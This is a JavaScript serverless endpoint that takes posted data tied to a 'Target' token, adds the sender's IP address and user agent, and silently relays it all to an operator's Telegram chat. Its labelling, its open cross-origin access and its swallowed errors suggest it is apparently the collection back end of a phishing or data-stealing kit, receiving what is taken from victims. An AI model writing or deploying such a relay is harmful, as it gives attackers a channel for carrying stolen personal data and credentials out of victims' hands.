// language: JavaScript, file: api/report.js
import axios from 'axios';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method !== 'POST') return res.status(405).end();
  const { type, data, token } = req.body || {};
  const ip = (req.headers['x-forwarded-for'] || 'Unknown').split(',')[0];
  const ua = req.headers['user-agent'] || 'Unknown';
  const text = `📥 *${type}*\nTarget: \`${token}\`\nIP: \`${ip}\`\nUA: \`${ua.slice(0, 80)}\`\n\`\`\`json\n${JSON.stringify(data, null, 2).slice(0, 3000)}\n\`\`\``;
  try {
    await axios.post(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
      chat_id: process.env.ADMIN_CHAT_ID,
      text,
      parse_mode: 'Markdown',
    });
  } catch (e) {}
  res.status(200).json({ status: 'ok' });
}
